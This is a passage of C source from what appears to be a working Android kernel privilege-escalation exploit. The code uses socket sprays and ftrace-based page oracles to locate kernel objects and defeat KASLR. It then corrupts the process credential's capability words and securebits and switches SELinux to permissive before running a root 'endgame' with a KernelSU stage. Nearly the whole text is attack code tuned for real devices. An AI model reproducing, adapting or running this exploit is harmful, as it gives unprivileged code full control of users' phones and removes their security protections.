		       "!enable_event:sock:inet_sock_set_state");
	(void)tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		       "!enable_event:kmem:mm_page_alloc");
	(void)tf_write("/sys/kernel/tracing/tracing_on", "0");
	/* Keep enough room for post-map mm_page_alloc records. */
	(void)tf_write("/sys/kernel/tracing/buffer_size_kb", "65536");
	for (cpu = 0; cpu < made; cpu++)
		if (g_map_addr[cpu])
			count++;
	fprintf(stderr, "[S] map records=%d bad=%d mapped=%d\n",
		seen, bad, count);
	fflush(stderr);
	return count;
}

static int trace_pick_group(int made, unsigned long *skaddr_out)
{
	int i, j, best = -1, best_count = -1;

	for (i = 0; i < made; i++) {
		unsigned long page;
		int count = 0;
		if (!g_map_addr[i])
			continue;
		page = g_map_addr[i] & ~KP_BASE_MASK;
		for (j = 0; j < made; j++)
			if (g_map_addr[j] &&
			    (g_map_addr[j] & ~KP_BASE_MASK) == page)
				count++;
		if (count > best_count) {
			best_count = count;
			best = i;
		}
	}
	if (best < 0)
		return -1;
	*skaddr_out = g_map_addr[best];
	return best;
}

/*
 * Every value the PFN-oracle chain dereferences, and no others.
 *
 * The template's check also demanded the legacy oops path's CTL/ANCHOR
 * symbols.  That path reads kernel memory by faulting inside
 * /proc/sys/debug/exception-trace, which only works with panic_on_oops=0 -
 * every Android build ships panic_on_oops=1 - so it is not part of this port
 * and a profile is not asked for its symbols.
 */
int kernel_params_complete(void)
{
	return KP_KASLR_ALIGN != 0 && KP_KASLR_MAX_SLIDE != 0 &&
	       KP_BASE_MASK != 0 && KP_DIRECT_MAP_BASE != 0 &&
	       KP_PAGE_OFFSET != 0 &&
	       KP_EVENT_INET_SOCK_SET_STATE != 0 &&
	       KP_EVENT_KMEM_CACHE_ALLOC != 0 &&
	       KP_EVENT_MM_PAGE_ALLOC != 0 && KP_MEMSTART_ALIGN != 0 &&
	       KP_UDS_ORDER != 0 && KP_UDS_GFP != 0 &&
	       KP_UDS_HEADER_LEN != 0 && KP_TCPV6_REQ_BYTES != 0 &&
	       KP_CRED_REQ_BYTES != 0 &&
	       KP_PREPARE_CREDS_CALLSITE_OFF != 0 &&
	       KP_PREPARE_CREDS != 0 &&
	       KP_TCP_MEMORY_PER_CPU_FW_ALLOC != 0 &&
	       KP_SOCK_RFREE_JT != 0 && KP_SOCK_WFREE_JT != 0 &&
	       KP_SELINUX_STATE != 0 &&
	       KP_OFF_CRED_UID != 0 &&
	       KP_OFF_CRED_GID != 0 && KP_OFF_CRED_EUID != 0 &&
	       KP_OFF_CRED_EGID != 0 && KP_OFF_CRED_FSUID != 0 &&
	       KP_OFF_CRED_FSGID != 0 && KP_OFF_CRED_CAP_PRM != 0 &&
	       KP_OFF_CRED_CAP_EFF != 0 && KP_OFF_CRED_CAP_BSET != 0 &&
	       KP_OFF_CRED_CAP_INH != 0 && KP_OFF_CRED_SECUREBITS != 0 &&
	       KP_OFF_SOCK_RMEM_ALLOC != 0 &&
	       KP_OFF_SOCK_SK_PROT != 0 &&
	       KP_OFF_SOCK_SK_FORWARD_ALLOC != 0 &&
	       KP_OFF_SOCK_SK_WMEM_ALLOC != 0 &&
	       KP_OFF_PROTO_MEMORY_ALLOCATED != 0 &&
	       KP_OFF_PROTO_PER_CPU_FW_ALLOC != 0 &&
	       KP_OFF_SKB_SK != 0 && KP_OFF_SKB_DESTRUCTOR != 0 &&
	       KP_OFF_SKB_TRUESIZE != 0 && KP_OFF_SKB_USERS != 0 &&
	       KP_OFF_SKB_HEAD != 0 && KP_OFF_SKB_END != 0 &&
	       KP_OFF_SKB_CLONED != 0 &&
	       KP_OFF_SKB_ACTIVE_EXTENSIONS != 0 &&
	       KP_OFF_SKB_FCLONE_REF != 0 &&
	       KP_OFF_SKB_SHINFO_DATAREF != 0 &&
	       KP_OFF_IPV6_PINFO_ACL != 0 &&
	       KP_OFF_IPV6_PINFO_OPT != 0 &&
	       KP_OFF_IPV6_PINFO_PKTOPTIONS != 0 &&
	       KP_OFF_IPV6_PINFO_RXPMTU != 0 &&
	       KP_TCPV6_OBJECT_BYTES != 0 &&
	       KP_TCPV6_OBJECTS_PER_SLAB != 0 &&
	       KP_OFF_TCP6_PINFO != 0 &&
	       KP_OFF_FAKE_SKB != 0 && KP_OFF_FAKE_SHINFO != 0 &&
	       KP_OFF_FAKE_SOCK != 0 && KP_OFF_FAKE_PROTO != 0 &&
	       KP_OFF_FAKE_DUMMY != 0 &&
	       KP_CHURN_ROUNDS != 0 && KP_CHURN_SOCKETS != 0;
}

/*
 * Hand the freed tcp6_sock slabs back to buddy.
 *
 * Closing the parents only makes the objects free: SLUB keeps their slabs on
 * the node's partial list and does not return a page to buddy until that list
 * is over min_partial, so a spray of KP_UDS_PAIRS dgrams recycles the same
 * handful of pages forever and never reaches the ones we need.  Churning the
 * same cache (open and close a batch of plain AF_INET6 sockets) pushes the
 * list past its limit, and the pages the parents were on come back.
 *
 * The settle delay matters: the listener object is freed through
 * SOCK_DIAG/RCU, so churning immediately after close() only churns slabs that
 * still hold live parents.  Both values are profile fields because min_partial
 * and the RCU grace depend on the build.
 */
static void release_stale_slabs(void)
{
	unsigned int r;

	if (!KP_RELEASE_DELAY_MS || !KP_CHURN_ROUNDS || !KP_CHURN_SOCKETS)
		return;
	usleep((useconds_t)KP_RELEASE_DELAY_MS * 1000);
	for (r = 0; r < KP_CHURN_ROUNDS; r++) {
		unsigned int opened = 0, i;
		int *fd = malloc(sizeof(int) * KP_CHURN_SOCKETS);

		if (!fd)
			return;
		for (i = 0; i < KP_CHURN_SOCKETS; i++) {
			int s = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
			if (s < 0)
				break;
			fd[opened++] = s;
		}
		for (i = 0; i < opened; i++)
			close(fd[i]);
		free(fd);
		fprintf(stderr, "[S] churn %u: %u sockets\n", r, opened);
		fflush(stderr);
	}
}

int uar466_engine_main(int argc, char **argv)
{
	if (!kernel_params_complete()) {
		fprintf(stderr,
			"[-] profile is missing kernel parameters for "
			"%s; refusing to run\n", KP_KERNEL_RELEASE);
		return 1;
	}
	int par[NT];
	int ch[NT][NCH];
	int made = 0;
	int i;
	int k;
	char *log;
	int found_i;
	unsigned long np = 0;
	int t;
	/*
	 * The PFN-oracle chain, always.  The template gated it on
	 * UAR466_SAFE_WAIT_MAP because the other chain was its default research
	 * path; here the other chain cannot run at all (panic_on_oops=1), so a
	 * run that silently fell back to it would only crash the phone.
	 */
	int safe_i = -1;
	unsigned long safe_skaddr = 0;
	unsigned long safe_slide = 0;

	g_cred = 0;
	if (trace_cred_and_slide(&g_cred, &safe_slide) < 0) {
		fprintf(stderr, "[S] cred/slide leak failed\n");
		return 1;
	}
	if ((safe_slide & (KP_KASLR_ALIGN - 1)) ||
	    safe_slide > KP_KASLR_MAX_SLIDE) {
		fprintf(stderr, "[S] bad slide %lx\n", safe_slide);
		return 1;
	}
	fprintf(stderr, "[S] cred=%lx slide=%lx\n", g_cred, safe_slide);
	for (i = 0; i < NT; i++) {
		par[i] = -1;
		for (k = 0; k < NCH; k++)
			ch[i][k] = -1;
	}
	for (i = 0; i < NT; i++) {
		if (make_trigger((uint16_t)(UAR466_BASE_PORT + i), &par[i], ch[i], NCH))
			break;
		made++;
		if ((made & 15) == 0)
			fprintf(stderr, "[X] made=%d\n", made);
	}
	fprintf(stderr, "[X] triggers=%d\n", made);
	if (made < 8)
		return 1;
	{
		int mapped = trace_collect_map(made);
		safe_i = trace_pick_group(made, &safe_skaddr);
		if (safe_i < 0 || !safe_skaddr ||
		    (safe_skaddr & KP_BASE_MASK) % kp_object_bytes_for_modulo()) {
			fprintf(stderr, "[S] map failed mapped=%d best=%d\n",
				mapped, safe_i);
			return 1;
		}
		fprintf(stderr,
			"[S] mapped=%d map group=%d skaddr=%lx slide=%lx cpu=%d\n",
			mapped, safe_i, safe_skaddr, safe_slide, g_trace_cpu);
		{
			int distinct = 0, hit = 0, full_hit = 0;
			for (i = 0; i < made; i++) {
				unsigned long pg;
				int first = 1, j, cnt = 0;
				if (!g_map_addr[i])
					continue;
				pg = g_map_addr[i] & ~KP_BASE_MASK;
				for (j = 0; j < i; j++)
					if (g_map_addr[j] &&
					    (g_map_addr[j] & ~KP_BASE_MASK) == pg) {
						first = 0;
						break;
					}
				if (!first)
					continue;
				distinct++;
				for (j = 0; j < made; j++)
					if (g_map_addr[j] &&
					    (g_map_addr[j] & ~KP_BASE_MASK) == pg)
						cnt++;
				if (oracle_has(pg)) {
					hit++;
					if (cnt == KP_TCPV6_OBJECTS_PER_SLAB)
						full_hit++;
				}
			}
			fprintf(stderr,
				"[O] order3_alloc=%d mapped_pages=%d oracle_hit=%d full_hit=%d\n",
				g_oracle_n, distinct, hit, full_hit);
			{
				unsigned long cand[32];
				int ccnt[32];
				int nc = 0, a, b;
				for (i = 0; i < made; i++) {
					unsigned long pg;
					int first = 1, j;
					if (!g_map_addr[i])
						continue;
					pg = g_map_addr[i] & ~KP_BASE_MASK;
					for (j = 0; j < i; j++)
						if (g_map_addr[j] &&
						    (g_map_addr[j] & ~KP_BASE_MASK) == pg)
							first = 0;
					if (!first)
						continue;
					for (j = 0; j < g_oracle_n; j++) {
						unsigned long d = g_oracle_pages[j] - pg;
						if (d & 0x3fffffffUL)
							continue;
						for (a = 0; a < nc; a++)
							if (cand[a] == d)
								break;
						if (a == nc && nc < 32) {
							cand[nc] = d;
							ccnt[nc] = 0;
							nc++;
						}
						if (a < nc)
							ccnt[a]++;
					}
				}
				for (a = 0; a < nc; a++)
					for (b = a + 1; b < nc; b++)
						if (ccnt[b] > ccnt[a]) {
							unsigned long td = cand[a];
							int tc = ccnt[a];
							cand[a] = cand[b];
							ccnt[a] = ccnt[b];
							cand[b] = td;
							ccnt[b] = tc;
						}
				for (a = 0; a < nc && a < 4; a++)
					fprintf(stderr,
						"[O] memstart cand=%lx count=%d\n",
						cand[a], ccnt[a]);
			}
			fflush(stderr);
		}
		if (getenv("UAR466_ORACLE_DRY"))
			return 0;
		if (calibrate_memstart_sockets() < 0) {
			fprintf(stderr,
				"[O] socket memstart calibration failed; UDS fallback will run\n");
			fflush(stderr);
		}
	}
	if (getenv("UAR466_PAUSE_AFTER_TRIGGERS")) {
		fprintf(stderr, "[T] triggers ready; pausing for mapping\n");
		fflush(stderr);
		sleep(60);
		return 0;
	}
	for (i = 0; i < NWORK; i++) {
		pthread_t th;
		w_fd[i] = -1;
		if (pipe(w_ctl[i])) {
			w_ctl[i][0] = w_ctl[i][1] = -1;
			continue;
		}
		pthread_create(&th, NULL, worker_main, (void *)(long)i);
		pthread_detach(th);
	}
	fprintf(stderr, "[X] pool=%d\n", NWORK);
	for (i = 0; i < made; i++) {
		close(par[i]);
		par[i] = -1;
	}
	fprintf(stderr,
		"[S] parents closed; churning TCPv6 to release their slabs\n");
	release_stale_slabs();
	fprintf(stderr, "[S] slab release done\n");
	{
		int s;
		int rcv = 1 << 21;
		unsigned char *spk = malloc(UDS_LEN);
		int sent;
		if (!spk)
			return 1;
		g_pl = spk;
		g_B = safe_skaddr & ~KP_BASE_MASK;
		g_slide = safe_slide;
		/*
		 * Arm the initial UDS pages with the real cap target, not a no-op,
		 * so even an unchanged page writes.
		 */
		if (g_cred)
			build_safe_rfree_write(g_cred + KP_OFF_CRED_CAP_EFF);
		else
			build_safe_rfree_write(g_B + KP_OFF_FAKE_DUMMY);
		uds_used = 0;
		for (s = 0; s < UDS_PAIRS; s++) {
			int sv[2];
			if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv))
				break;
			setsockopt(sv[0], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
			setsockopt(sv[1], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
			uds_sv[s][0] = sv[0];
			uds_sv[s][1] = sv[1];
			uds_cnt[s] = 0;
			uds_used++;
		}
		sent = uds_send_all(spk);
		fprintf(stderr, "[X] uds=%d pairs=%d\n", sent, uds_used);
	}
	log = malloc(1 << 18);
	if (!log)
		return 1;
	found_i = safe_i;
	np = safe_skaddr + KP_OFF_TCP6_PINFO;
	fprintf(stderr, "[S] using mapped group %d np=%lx\n", found_i, np);
	{
		unsigned long B = np & ~KP_BASE_MASK;
		unsigned char *pl = calloc(1, UDS_LEN);
		if (!pl)
			return 1;
		{
			unsigned long off = np & KP_BASE_MASK;
			int jj;
			int pinfo_ok = 0;
			for (jj = 0; jj < KP_TCPV6_OBJECTS_PER_SLAB; jj++)
				if (off == (unsigned long)jj * KP_TCPV6_OBJECT_BYTES +
					   KP_OFF_TCP6_PINFO)
					pinfo_ok = 1;
			if (!np || !pinfo_ok) {
				fprintf(stderr, "[X] np not a pinfo pointer: %lx\n",
					np);
				return 1;
			}
		}
		fprintf(stderr, "[X] hit B=%lx slide=%lx\n", B, safe_slide);
		/*
		 * Porting gate: stop after the leak and the trigger mapping, before
		 * the first write.  The porting harness creates the file.
		 */
		{
			const char *gate = getenv("UAR466_LEAK_GATE");
			if (gate && *gate) {
				fprintf(stderr, "[L] leak gate: waiting for %s\n", gate);
				fflush(stderr);
				while (access(gate, F_OK) != 0)
					sleep(1);
				fprintf(stderr, "[L] leak gate released\n");
				fflush(stderr);
			}
		}
		g_pl = pl;
		g_B = B;
		g_slide = safe_slide;
		{
			struct safe_page {
				unsigned long page;
				int idx;
				int count;
			} pages[NT];
			unsigned long selinux = KP_SELINUX_STATE + safe_slide;
			int npages = 0, full_pages = 0, mapped = 0, p, q, kk, w;
			int cap_tries = 0, selinux_ok = 0;
			if (!g_cred) {
				fprintf(stderr, "[SAFE] no cred\n");
				fflush(stderr);
				sleep(300);
				return 1;
			}
			fprintf(stderr, "[SAFE] cred=%lx cap_target=%lx\n",
				g_cred, g_cred + KP_OFF_CRED_CAP_EFF);
			fflush(stderr);
			for (i = 0; i < made; i++) {
				unsigned long pg;
				if (!g_map_addr[i])
					continue;
				mapped++;
				pg = g_map_addr[i] & ~KP_BASE_MASK;
				for (q = 0; q < npages; q++)
					if (pages[q].page == pg)
						break;
				if (q == npages) {
					pages[npages].page = pg;
					pages[npages].idx = i;
					pages[npages].count = 0;
					npages++;
				}
				pages[q].count++;
			}
			for (p = 0; p < npages; p++)
				for (q = p + 1; q < npages; q++)
					if (pages[q].count > pages[p].count) {
						struct safe_page tmp = pages[p];
						pages[p] = pages[q];
						pages[q] = tmp;
					}
			for (p = 0; p < npages; p++)
				if (pages[p].count == KP_TCPV6_OBJECTS_PER_SLAB)
					full_pages++;
			fprintf(stderr,
				"[SAFE] candidate pages=%d full=%d mapped=%d\n",
				npages, full_pages, mapped);
			fflush(stderr);
			/* Enable mm_page_alloc for the UDS page oracle. */
			(void)tf_write(
				"/sys/kernel/tracing/events/kmem/rss_stat/trigger",
				"enable_event:kmem:mm_page_alloc");
			(void)tf_write("/sys/kernel/tracing/tracing_on", "1");
			oracle_discard();
			g_oracle_n = 0;
			/* Calibrate memstart_addr from a fresh spray. */
			for (t = 0; t < 12 && !g_memstart_valid; t++) {
				int csent;
				oracle_discard();
				csent = uds_send_all(g_pl);
				oracle_collect_for_spray();
				fprintf(stderr,
					"[O] calib=%d sent=%d oracle=%d\n",
					t, csent, g_oracle_n);
				fflush(stderr);
				if (g_oracle_n > 0)
					(void)derive_memstart();
				if (!g_memstart_valid)
					usleep(30000);
			}
			if (!g_memstart_valid) {
				fprintf(stderr, "[O] memstart calibration failed\n");
				fflush(stderr);
				sleep(300);
				return 1;
			}
			{
				int resprays = 0, oracle_hits = 0, closed_kk;
				int sent = 0;
				unsigned long Q;
				int gi, all_ok = 1;
				int phase;

				/*
				 * The rfree write adds -pages to the target and
				 * resets the shared tcp per-cpu reserve to zero
				 * only when it actually fires.  A close does not
				 * always hit a socket that carries the stale
				 * pinfo, so each phase keeps closing children
				 * until the observed capability word changes
				 * (or the retry budget runs out):
				 *
				 *   0: CapEff  -257 (probe + write)
				 *   1: CapEff  -384 only if bit 7 is still clear
				 *   2: CapPrm  -257
				 *   3: CapPrm  -384 only if bit 7 is still clear
				 *   4: CapBnd  -257
				 *
				 * Once phase 0 fires, the per-cpu reserve is zero,
				 * so 2 and 4 subtract exactly 257.  A zero 64-bit
				 * cap word becomes 0xfffffffffffffeff; CapBnd
				 * 0x8000c0 becomes 0x7fffbf, keeping CAP_SETUID,
				 * CAP_SYS_MODULE and CAP_SYS_ADMIN across exec.
				 */
				for (phase = 0; phase < 6;) {
					unsigned int off = phase <= 1
						? KP_OFF_CRED_CAP_EFF
						: (phase <= 3
						   ? KP_OFF_CRED_CAP_PRM
						   : (phase == 4
							      ? KP_OFF_CRED_CAP_BSET
							      : KP_OFF_CRED_CAP_INH));
					unsigned long amt =
						(phase == 1 || phase == 3)
							? 384 : 257;
					unsigned long long cur0;
					int changed = 0, step_tries = 0;

					if (read_self_cap_word(off, &cur0)) {
						fprintf(stderr,
							"[SAFE] cannot read caps\n");
						fflush(stderr);
						all_ok = 0;
						break;
					}
					for (;;) {
						int pg_i = -1;
						if (step_tries >= 48 ||
						    resprays > 3000)
							break;
						for (p = 0; p < npages; p++) {
							int has = 0;
							if (!oracle_has(
								    pages[p].page))
								continue;
							for (i = 0;
							     i < made && !has;
							     i++) {
								if (!g_map_addr[i] ||
								    (g_map_addr[i] &
								     ~KP_BASE_MASK) !=
									    pages[p].page)
									continue;
								for (kk = 0;
								     kk < NCH;
								     kk++)
									if (ch[i][kk] >=
									    0) {
										has = 1;
										break;
									}
							}
							if (has) {
								pg_i = p;
								break;
							}
						}
						if (pg_i < 0) {
							resprays++;
							oracle_discard();
							sent = uds_send_all(
								g_pl);
							oracle_collect_for_spray();
							if ((resprays & 15) == 0) {
								fprintf(stderr,
									"[O] respray=%d oracle=%d sent=%d\n",
									resprays,
									g_oracle_n,
									sent);
								fflush(stderr);
							}
							usleep(20000);
							continue;
						}
						Q = pages[pg_i].page;
						g_B = Q;
						build_safe_rfree_write_amt(
							g_cred + off, amt);
						oracle_discard();
						sent = uds_send_all(g_pl);
						oracle_collect_for_spray();
						if (!oracle_has(Q)) {
							resprays++;
							continue;
						}
						oracle_hits++;
						gi = -1;
						for (i = 0;
						     i < made && gi < 0;
						     i++) {
							if (!g_map_addr[i] ||
							    (g_map_addr[i] &
							     ~KP_BASE_MASK) != Q)
								continue;
							for (kk = 0;
							     kk < NCH; kk++)
								if (ch[i][kk] >=
								    0) {
									gi = i;
									break;
								}
						}
						if (gi < 0)
							continue;
						closed_kk = 0;
						for (kk = 0;
						     kk < NCH &&
						     closed_kk < 4 && !changed;
						     kk++) {
							int fd = ch[gi][kk];
							unsigned long long cur1;
							if (fd < 0)
								continue;
							ch[gi][kk] = -1;
							closed_kk++;
							cap_tries++;
							step_tries++;
							close_via_thread(fd,
									 0);
							for (w = 0; w < 5;
							     w++) {
								usleep(20000);
								if (read_self_cap_word(
									    off,
									    &cur1))
									break;
								if (cur1 !=
								    cur0) {
									changed = 1;
									break;
								}
							}
						}
						fprintf(stderr,
							"[O] phase=%d off=%x amt=%lu verified=%lx oracle=%d sent=%d closed=%d changed=%d\n",
							phase, off, amt, Q,
							g_oracle_n, sent,
							closed_kk, changed);
						fflush(stderr);
						if (changed)
							break;
					}
					if (!changed) {
						fprintf(stderr,
							"[SAFE] phase %d write missed verified pages\n",
							phase);
						fflush(stderr);
						all_ok = 0;
						break;
					}
					{
						unsigned long long cur1;
						if (read_self_cap_word(off,
								       &cur1)) {
							all_ok = 0;
							break;
						}
						fprintf(stderr,
							"[SAFE] phase=%d %s=%llx\n",
							phase,
							off == KP_OFF_CRED_CAP_EFF
								? "cap_eff"
								: (off ==
									   KP_OFF_CRED_CAP_PRM
								   ? "cap_prm"
								   : (off ==
									      KP_OFF_CRED_CAP_BSET
									  ? "cap_bset"
									  : "cap_inh")),
							cur1);
						fflush(stderr);
						if (phase == 0 || phase == 1) {
							if (cur1 & 0x80ULL)
								phase = 2;
							else if (phase == 0)
								phase = 1;
							else {
								all_ok = 0;
								break;
							}
						} else if (phase == 2 ||
							   phase == 3) {
							if (cur1 & 0x80ULL)
								phase = 4;
							else if (phase == 2)
								phase = 3;
							else {
								all_ok = 0;
								break;
							}
						} else if (phase == 4) {
							phase = 5;
						} else {
							phase = 6;
						}
					}
				}
				if (all_ok) {
					unsigned long long prm1, eff1, bnd1;
					unsigned long long need =
						(1ULL << 1) | (1ULL << 7) |
						(1ULL << 16) | (1ULL << 21);
					if (read_self_caps(&prm1, &eff1,
							   &bnd1) == 0)
						fprintf(stderr,
							"[SAFE] cap_eff=%llx cap_prm=%llx cap_bset=%llx after %d attempts, verified=%d resprays=%d (uid=%d)\n",
							eff1, prm1, bnd1,
							cap_tries, oracle_hits,
							resprays, getuid());
					else
						all_ok = 0;
					fflush(stderr);
					if (all_ok &&
					    ((eff1 & 0x80ULL) == 0 ||
					     (prm1 & 0x80ULL) == 0 ||
					     (bnd1 & need) != need)) {
						fprintf(stderr,
							"[SAFE] capability mask incomplete\n");
						fflush(stderr);
						all_ok = 0;
					}
				}
				if (!all_ok) {
					fprintf(stderr,
						"[SAFE] capability writes failed\n");
					fflush(stderr);
					sleep(300);
					return 1;
				}
				resprays = 0;

				/*
				 * Clear SECBIT_NOROOT (bit 0) in cred->securebits.
				 * Android starts with securebits 0x2f; the locked
				 * NOROOT bit makes handle_privileged_root() skip
				 * rebuilding capabilities at execve even for uid 0.
				 * The wfree write subtracts 1 from the 32-bit word,
				 * so 0x2f becomes 0x2e and bit 0 clears without a
				 * borrow into cap_inheritable.
				 */
				if ((prctl(PR_GET_SECUREBITS, 0, 0, 0, 0) & 1) != 0) {
					int sb_ok = 0;
					unsigned long sb_target =
						g_cred + KP_OFF_CRED_SECUREBITS;

					for (;;) {
						int pg_i = -1;
						int self_tries = 0;
						if (resprays > 240)
							break;
						for (p = 0; p < npages; p++) {
							int has = 0;
							if (!oracle_has(pages[p].page))
								continue;
							for (i = 0;
							     i < made && !has;
							     i++) {
								if (!g_map_addr[i] ||
								    (g_map_addr[i] &
								     ~KP_BASE_MASK) !=
									    pages[p].page)
									continue;
								for (kk = 0;
								     kk < NCH;
								     kk++)
									if (ch[i][kk] >=
									    0) {
										has = 1;
										break;
									}
							}
							if (has) {
								pg_i = p;
								break;
							}
						}
						if (pg_i < 0) {
							resprays++;
							oracle_discard();
							sent = uds_send_all(
								g_pl);
							oracle_collect_for_spray();
							usleep(20000);
							continue;
						}
						Q = pages[pg_i].page;
						g_B = Q;
						build_safe_wfree_write(
							sb_target);
						oracle_discard();
						sent = uds_send_all(g_pl);
						oracle_collect_for_spray();
						if (!oracle_has(Q)) {
							resprays++;
							continue;
						}
						gi = -1;
						for (i = 0;
						     i < made && gi < 0;
						     i++) {
							if (!g_map_addr[i] ||
							    (g_map_addr[i] &
							     ~KP_BASE_MASK) != Q)
								continue;
							for (kk = 0;
							     kk < NCH;
							     kk++)
								if (ch[i][kk] >=
								    0) {
									gi = i;
									break;
								}
						}
						if (gi < 0)
							continue;
						for (kk = 0;
						     kk < NCH &&
						     self_tries < 4 && !sb_ok;
						     kk++) {
							int fd = ch[gi][kk];
							if (fd < 0)
								continue;
							ch[gi][kk] = -1;
							self_tries++;
							close_via_thread(fd,
									 0);
							for (w = 0; w < 5;
							     w++) {
								long sb;
								usleep(20000);
								sb = prctl(
									PR_GET_SECUREBITS,
									0,
									0, 0, 0);
								if (sb >= 0 &&
								    (sb & 1) == 0) {
									sb_ok = 1;
									break;
								}
							}
						}
						fprintf(stderr,
							"[O] securebits verified=%lx oracle=%d sent=%d ok=%d\n",
							Q, g_oracle_n, sent,
							sb_ok);
						fflush(stderr);
						if (sb_ok)
							break;
					}
					if (!sb_ok) {
						fprintf(stderr,
							"[SAFE] securebits write did not land\n");
						fflush(stderr);
						sleep(300);
						return 1;
					}
					fprintf(stderr,
						"[SAFE] securebits=%lx\n",
						(unsigned long)prctl(
							PR_GET_SECUREBITS,
							0, 0, 0, 0));
					fflush(stderr);
				}

				/*
				 * --- SELinux write: only on a PFN-verified page ---
				 * The write subtracts 1 from the 32-bit word holding
				 * enforcing at byte 0.  If enforcement is already 0,
				 * subtracting again borrows into checkreqprot and
				 * clears selinux_state.initialized, which breaks
				 * getpeercon()/property access and leaves adb reboot
				 * unable to set sys.powerctl.  Skip when permissive.
				 */
				if (read_selinux_enforce() == 0) {
					selinux_ok = 1;
					fprintf(stderr,
						"[O] selinux already permissive; skipping write\n");
					fflush(stderr);
				} else for (;;) {
					int pg_i = -1;
					int self_tries = 0;
					if (resprays > 240)
						break;
					for (p = 0; p < npages; p++) {
						int has = 0;
						if (!oracle_has(pages[p].page))
							continue;
						for (i = 0; i < made && !has; i++) {
							if (!g_map_addr[i] ||
							    (g_map_addr[i] & ~KP_BASE_MASK) !=
							    pages[p].page)
								continue;
							for (kk = 0; kk < NCH; kk++)
								if (ch[i][kk] >= 0) {
									has = 1;
									break;
								}
						}
						if (has) {
							pg_i = p;
							break;
						}
					}
					if (pg_i < 0) {
						resprays++;
						oracle_discard();
						sent = uds_send_all(g_pl);
						oracle_collect_for_spray();
						if (sent == 0) {
							fprintf(stderr,
								"[O] selinux respray sent=0 resprays=%d oracle=%d\n",
								resprays, g_oracle_n);
							fflush(stderr);
						}
						usleep(20000);
						continue;
					}
					Q = pages[pg_i].page;
					g_B = Q;
					build_safe_wfree_write(selinux);
					oracle_discard();
					sent = uds_send_all(g_pl);
					oracle_collect_for_spray();
					if (!oracle_has(Q)) {
						resprays++;
						continue;
					}
					gi = -1;
					for (i = 0; i < made && gi < 0; i++) {
						if (!g_map_addr[i] ||
						    (g_map_addr[i] & ~KP_BASE_MASK) != Q)
							continue;
						for (kk = 0; kk < NCH; kk++)
							if (ch[i][kk] >= 0) {
								gi = i;
								break;
							}
					}
					if (gi < 0)
						continue;
					for (kk = 0; kk < NCH && self_tries < 4 &&
					     !selinux_ok; kk++) {
						int fd = ch[gi][kk];
						if (fd < 0)
							continue;
						ch[gi][kk] = -1;
						self_tries++;
						close_via_thread(fd, 0);
						for (w = 0; w < 5; w++) {
							usleep(20000);
							if (read_selinux_enforce() == 0) {
								selinux_ok = 1;
								break;
							}
						}
					}
					fprintf(stderr,
						"[O] selinux verified=%lx oracle=%d sent=%d ok=%d\n",
						Q, g_oracle_n, sent, selinux_ok);
					fflush(stderr);
					if (selinux_ok)
						break;
				}
			}
			if (!selinux_ok) {
				fprintf(stderr,
					"[SAFE] selinux write did not land\n");
				fflush(stderr);
				sleep(300);
				return 1;
			}
			{
				unsigned long long prm1 = 0, eff1 = 0, bnd1 = 0;
				(void)read_self_caps(&prm1, &eff1, &bnd1);
				fprintf(stderr,
					"[SAFE] selinux permissive (uid=%d) cap_eff=%llx cap_prm=%llx cap_bset=%llx\n",
					getuid(), eff1, prm1, bnd1);
				fflush(stderr);
			}
			/*
			 * The template injects an execve into ueventd and serves a
			 * root_payload over a local socket.  This project already
			 * owns a real endgame: the live cred now has CAP_SETUID,
			 * so setuid(0) gives uid 0 and the bounding set grants the
			 * capabilities execve keeps (the KernelSU stage runs in a
			 * worker).  Returns only on failure.
			 */
			uar466_endgame(g_cred, safe_slide);
			fprintf(stderr, "[SAFE] endgame failed\n");
			fflush(stderr);
			sleep(300);
			return 1;
		}
	}
	fprintf(stderr, "[X] done\n");
	return 0;
}
